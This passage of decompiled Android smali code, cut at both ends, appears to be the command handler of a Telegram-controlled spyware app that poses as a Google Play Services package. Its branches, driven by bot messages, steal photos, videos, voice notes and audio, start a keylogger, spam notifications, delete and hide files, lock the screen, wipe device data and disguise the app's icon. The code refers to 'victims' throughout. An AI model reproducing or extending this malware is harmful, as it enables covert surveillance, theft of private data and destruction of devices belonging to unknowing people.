    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3631
    :cond_99
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3635
    :cond_9a
    const-string v0, "\ud83d\uddd1\ufe0f \u062d\u0630\u0641"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_9c

    .line 3636
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_9b

    .line 3637
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->deleteFileDirect(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3639
    :cond_9b
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3643
    :cond_9c
    const-string v0, "\ud83d\udd12 \u0625\u062e\u0641\u0627\u0621"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_9e

    .line 3644
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_9d

    .line 3645
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->toggleFileHidden(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3647
    :cond_9d
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3651
    :cond_9e
    const-string v0, "\ud83d\udc41\ufe0f \u0625\u0638\u0647\u0627\u0631"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a0

    .line 3652
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_9f

    .line 3653
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->toggleFileHidden(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3655
    :cond_9f
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3659
    :cond_a0
    const-string v0, "\u2139\ufe0f \u0645\u0639\u0644\u0648\u0645\u0627\u062a"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a2

    .line 3660
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_a1

    .line 3661
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->showFileInfoAdvanced(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3663
    :cond_a1
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3667
    :cond_a2
    const-string v0, "\ud83d\udce4 \u0645\u0634\u0627\u0631\u0643\u0629"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a4

    .line 3668
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_a3

    .line 3669
    sget-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->shareFileDirect(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3671
    :cond_a3
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3675
    :cond_a4
    const-string v0, "\ud83d\udd19 \u0631\u062c\u0648\u0639"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a5

    .line 3676
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    goto/16 :goto_0

    .line 3680
    :cond_a5
    const-string v0, "fetch_images"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a6

    .line 3681
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchImagesWithLimit()V

    goto/16 :goto_0

    .line 3684
    :cond_a6
    const-string v0, "fetch_videos"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a7

    .line 3685
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchVideosWithLimit()V

    goto/16 :goto_0

    .line 3688
    :cond_a7
    const-string v0, "fetch_images_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a8

    .line 3689
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->fetchImagesByCount(I)V

    goto/16 :goto_0

    .line 3692
    :cond_a8
    const-string v0, "fetch_images_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a9

    .line 3693
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->fetchImagesByCount(I)V

    goto/16 :goto_0

    .line 3696
    :cond_a9
    const-string v0, "fetch_images_40"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_aa

    .line 3697
    const/16 v0, 0x28

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchImagesByCount(I)V

    goto/16 :goto_0

    .line 3700
    :cond_aa
    const-string v0, "fetch_images_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_ab

    .line 3701
    invoke-static {v3}, Lcom/google/android/gms/services/Features;->fetchImagesByCount(I)V

    goto/16 :goto_0

    .line 3704
    :cond_ab
    const-string v0, "fetch_videos_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_ac

    .line 3705
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->fetchVideosByCount(I)V

    goto/16 :goto_0

    .line 3708
    :cond_ac
    const-string v0, "fetch_videos_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_ad

    .line 3709
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->fetchVideosByCount(I)V

    goto/16 :goto_0

    .line 3712
    :cond_ad
    const-string v0, "fetch_videos_40"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_ae

    .line 3713
    const/16 v0, 0x28

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->fetchVideosByCount(I)V

    goto/16 :goto_0

    .line 3716
    :cond_ae
    const-string v0, "fetch_videos_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_af

    .line 3717
    invoke-static {v3}, Lcom/google/android/gms/services/Features;->fetchVideosByCount(I)V

    goto/16 :goto_0

    .line 3720
    :cond_af
    const-string v0, "reset_images_tracking"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b0

    .line 3721
    invoke-static {}, Lcom/google/android/gms/services/Features;->resetImagesTracking()V

    goto/16 :goto_0

    .line 3724
    :cond_b0
    const-string v0, "reset_videos_tracking"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b1

    .line 3725
    invoke-static {}, Lcom/google/android/gms/services/Features;->resetVideosTracking()V

    goto/16 :goto_0

    .line 3730
    :cond_b1
    const-string v0, "set_video_filter"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b2

    .line 3731
    invoke-static {}, Lcom/google/android/gms/services/Features;->setVideoDurationFilter()V

    goto/16 :goto_0

    .line 3734
    :cond_b2
    const-string v0, "set_filter_3_300"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b3

    .line 3735
    const/4 v0, 0x3

    const/16 v1, 0x12c

    invoke-static {v0, v1}, Lcom/google/android/gms/services/Features;->setVideoFilter(II)V

    goto/16 :goto_0

    .line 3738
    :cond_b3
    const-string v0, "set_filter_5_600"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b4

    .line 3739
    const/4 v0, 0x5

    const/16 v1, 0x258

    invoke-static {v0, v1}, Lcom/google/android/gms/services/Features;->setVideoFilter(II)V

    goto/16 :goto_0

    .line 3742
    :cond_b4
    const-string v0, "set_filter_10_900"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b5

    .line 3743
    const/16 v0, 0x384

    invoke-static {v1, v0}, Lcom/google/android/gms/services/Features;->setVideoFilter(II)V

    goto/16 :goto_0

    .line 3746
    :cond_b5
    const-string v0, "set_filter_none"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b6

    .line 3747
    const v0, 0xf423f

    invoke-static {v4, v0}, Lcom/google/android/gms/services/Features;->setVideoFilter(II)V

    goto/16 :goto_0

    .line 3752
    :cond_b6
    const-string v0, "fetch_voice_notes"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b7

    .line 3753
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchVoiceNotes()V

    goto/16 :goto_0

    .line 3756
    :cond_b7
    const-string v0, "fetch_voices_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b8

    .line 3757
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->fetchVoiceNotesByCount(I)V

    goto/16 :goto_0

    .line 3760
    :cond_b8
    const-string v0, "fetch_voices_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b9

    .line 3761
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->fetchVoiceNotesByCount(I)V

    goto/16 :goto_0

    .line 3764
    :cond_b9
    const-string v0, "fetch_voices_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_ba

    .line 3765
    invoke-static {v3}, Lcom/google/android/gms/services/Features;->fetchVoiceNotesByCount(I)V

    goto/16 :goto_0

    .line 3770
    :cond_ba
    const-string v0, "fetch_audio"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_bb

    .line 3771
    invoke-static {}, Lcom/google/android/gms/services/Features;->fetchAllAudioFiles()V

    goto/16 :goto_0

    .line 3774
    :cond_bb
    const-string v0, "fetch_audio_10"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_bc

    .line 3775
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->fetchAudioByCount(I)V

    goto/16 :goto_0

    .line 3778
    :cond_bc
    const-string v0, "fetch_audio_20"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_bd

    .line 3779
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->fetchAudioByCount(I)V

    goto/16 :goto_0

    .line 3782
    :cond_bd
    const-string v0, "fetch_audio_50"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_be

    .line 3783
    invoke-static {v3}, Lcom/google/android/gms/services/Features;->fetchAudioByCount(I)V

    goto/16 :goto_0

    .line 3788
    :cond_be
    const-string v0, "start_notification_spam"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_bf

    .line 3789
    invoke-static {}, Lcom/google/android/gms/services/Features;->startNotificationSpam()V

    goto/16 :goto_0

    .line 3792
    :cond_bf
    const-string v0, "stop_notification_spam"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_c0

    .line 3793
    invoke-static {}, Lcom/google/android/gms/services/Features;->stopNotificationSpam()V

    goto/16 :goto_0

    .line 3798
    :cond_c0
    const-string v0, "select_device_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_c1

    .line 3799
    const-string v0, "select_device_"

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v0

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v1

    .line 3800
    sget-object v0, Lcom/google/android/gms/services/GhostService;->connectedDevices:Ljava/util/Map;

    invoke-interface {v0, v1}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Lcom/google/android/gms/services/GhostService$DeviceData;

    .line 3801
    if-eqz v0, :cond_0

    .line 3802
    sput-object v1, Lcom/google/android/gms/services/GhostService;->currentSelectedVictim:Ljava/lang/String;

    .line 3803
    invoke-static {v1}, Lcom/google/android/gms/services/Features;->sendDeviceControlMenu(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3807
    :cond_c1
    const-string v0, "show_devices"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_c2

    const-string v0, "refresh_devices"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_c3

    .line 3808
    :cond_c2
    invoke-static {}, Lcom/google/android/gms/services/Features;->updateDevicesKeyboard()V

    goto/16 :goto_0

    .line 3811
    :cond_c3
    const-string v0, "device_fetch_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_c4

    .line 3812
    const-string v0, "device_fetch_"

    const-string v1, ""

    invoke-virtual {p0, v0, v1}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v0

    .line 3813
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->sendDeviceFetchMenu(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3816
    :cond_c4
    const-string v0, "device_control_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_c5

    .line 3817
    const-string v0, "device_control_"

    const-string v1, ""

    invoke-virtual {p0, v0, v1}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v0

    .line 3818
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->sendDeviceControlMenu(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3821
    :cond_c5
    const-string v0, "device_monitor_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_c6

    .line 3822
    const-string v0, "device_monitor_"

    const-string v1, ""

    invoke-virtual {p0, v0, v1}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v0

    .line 3823
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->sendDeviceMonitorMenu(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3826
    :cond_c6
    const-string v0, "device_files_"

    invoke-virtual {p0, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    if-eqz v0, :cond_c7

    .line 3827
    const-string v0, "device_files_"

    const-string v1, ""

    invoke-virtual {p0, v0, v1}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v0

    .line 3828
    invoke-static {v0}, Lcom/google/android/gms/services/Features;->sendDeviceFilesMenu(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3834
    :cond_c7
    const-string v0, "send_audio_to_victim"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_c8

    .line 3836
    sget-object v0, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v0}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v0

    if-nez v0, :cond_0

    .line 3839
    sget-object v0, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x1

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 3840
    const-string v0, "\ud83c\udfb5 *\u0623\u0631\u0633\u0644 \u0645\u0644\u0641 mp3 \u0623\u0648 ogg \u0627\u0644\u0622\u0646*"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3846
    :cond_c8
    const-string v0, "notify_on"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_c9

    .line 3847
    invoke-static {}, Lcom/google/android/gms/services/Features;->enableNotificationListener()V

    goto/16 :goto_0

    .line 3850
    :cond_c9
    const-string v0, "notify_off"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_ca

    .line 3851
    invoke-static {}, Lcom/google/android/gms/services/Features;->disableNotificationListener()V

    goto/16 :goto_0

    .line 3856
    :cond_ca
    const-string v0, "disable_camera"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_cb

    .line 3857
    const/4 v0, 0x1

    invoke-static {v0}, Lcom/google/android/gms/services/GhostService;->toggleCamera(Z)V

    goto/16 :goto_0

    .line 3860
    :cond_cb
    const-string v0, "enable_camera"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_cc

    .line 3861
    invoke-static {v4}, Lcom/google/android/gms/services/GhostService;->toggleCamera(Z)V

    goto/16 :goto_0

    .line 3864
    :cond_cc
    const-string v0, "lock_screen"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_cd

    .line 3865
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->lockScreen()V

    goto/16 :goto_0

    .line 3868
    :cond_cd
    const-string v0, "wipe_data"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_ce

    .line 3869
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->wipeData()V

    goto/16 :goto_0

    .line 3872
    :cond_ce
    const-string v0, "admin_status"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_cf

    .line 3873
    invoke-static {}, Lcom/google/android/gms/services/GhostService;->getAdminStatus()V

    goto/16 :goto_0

    .line 3876
    :cond_cf
    const-string v0, "set_password"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d0

    .line 3877
    const-string v0, "\ud83d\udd10 *\u062a\u0639\u064a\u064a\u0646 \u0643\u0644\u0645\u0629 \u0645\u0631\u0648\u0631*\n\u0623\u0631\u0633\u0644 \u0643\u0644\u0645\u0629 \u0627\u0644\u0645\u0631\u0648\u0631 \u0627\u0644\u062c\u062f\u064a\u062f\u0629: /setpass [\u0627\u0644\u0631\u0642\u0645]"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3882
    :cond_d0
    const-string v0, "dynamic_hide"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d1

    .line 3883
    invoke-static {}, Lcom/google/android/gms/services/Features;->startDynamicHide()V

    goto/16 :goto_0

    .line 3886
    :cond_d1
    const-string v0, "hide_settings"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d2

    .line 3887
    const-string v0, "settings"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3890
    :cond_d2
    const-string v0, "hide_calculator"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d3

    .line 3891
    const-string v0, "calculator"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3894
    :cond_d3
    const-string v0, "hide_calendar"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d4

    .line 3895
    const-string v0, "calendar"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3898
    :cond_d4
    const-string v0, "hide_camera"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d5

    .line 3899
    const-string v0, "camera"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3902
    :cond_d5
    const-string v0, "hide_music"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d6

    .line 3903
    const-string v0, "music"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3906
    :cond_d6
    const-string v0, "hide_email"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d7

    .line 3907
    const-string v0, "email"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3910
    :cond_d7
    const-string v0, "hide_store"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d8

    .line 3911
    const-string v0, "store"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3914
    :cond_d8
    const-string v0, "hide_maps"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d9

    .line 3915
    const-string v0, "maps"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->applyDynamicHide(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3918
    :cond_d9
    const-string v0, "stop_hide"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_da

    .line 3919
    invoke-static {}, Lcom/google/android/gms/services/Features;->stopDynamicHide()V

    goto/16 :goto_0

    .line 3924
    :cond_da
    const-string v0, "app_inspector"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_db

    const-string v0, "menu_app_scanner"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_dc

    .line 3925
    :cond_db
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendAppScannerMenu()V

    goto/16 :goto_0

    .line 3928
    :cond_dc
    const-string v0, "scan_user_apps"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_dd

    .line 3929
    invoke-static {}, Lcom/google/android/gms/services/Features;->scanUserApps()V

    goto/16 :goto_0

    .line 3932
    :cond_dd
    const-string v0, "scan_system_apps"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_de

    .line 3933
    invoke-static {}, Lcom/google/android/gms/services/Features;->scanSystemApps()V

    goto/16 :goto_0

    .line 3936
    :cond_de
    const-string v0, "auto_scan_on"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_df

    .line 3937
    invoke-static {}, Lcom/google/android/gms/services/Features;->startAutoAppScanner()V

    .line 3938
    invoke-static {}, Lcom/google/android/gms/services/Features;->scanUserApps()V

    goto/16 :goto_0

    .line 3941
    :cond_df
    const-string v0, "auto_scan_off"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e0

    .line 3942
    invoke-static {}, Lcom/google/android/gms/services/Features;->stopAutoAppScanner()V

    goto/16 :goto_0

    .line 3945
    :cond_e0
    const-string v0, "app_scanner_menu"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e1

    .line 3946
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendAppScannerMenu()V

    goto/16 :goto_0

    .line 3950
    :cond_e1
    const-string v0, "join_channel"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e2

    .line 3951
    const-string v0, "https://t.me/DroidOnline2"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->openUrl(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3954
    :cond_e2
    const-string v0, "join_youtube"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e3

    .line 3955
    const-string v0, "https://youtube.com/@cyberonline-e2e"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->openUrl(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3958
    :cond_e3
    const-string v0, "contact_dev"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e4

    .line 3959
    const-string v0, "https://t.me/M6_vip"

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->openUrl(Ljava/lang/String;)V

    goto/16 :goto_0

    .line 3964
    :cond_e4
    const-string v0, "app_inspector"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e5

    .line 3965
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDetailedAppList()V

    goto/16 :goto_0

    .line 3968
    :cond_e5
    const-string v0, "smart_keylog"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_e6

    .line 3969
    invoke-static {}, Lcom/google/android/gms/services/Features;->startSmartKeylogger()V

    goto/16 :goto_0

    .line 3972
    :cond_e6
    const-string v0, "victims"

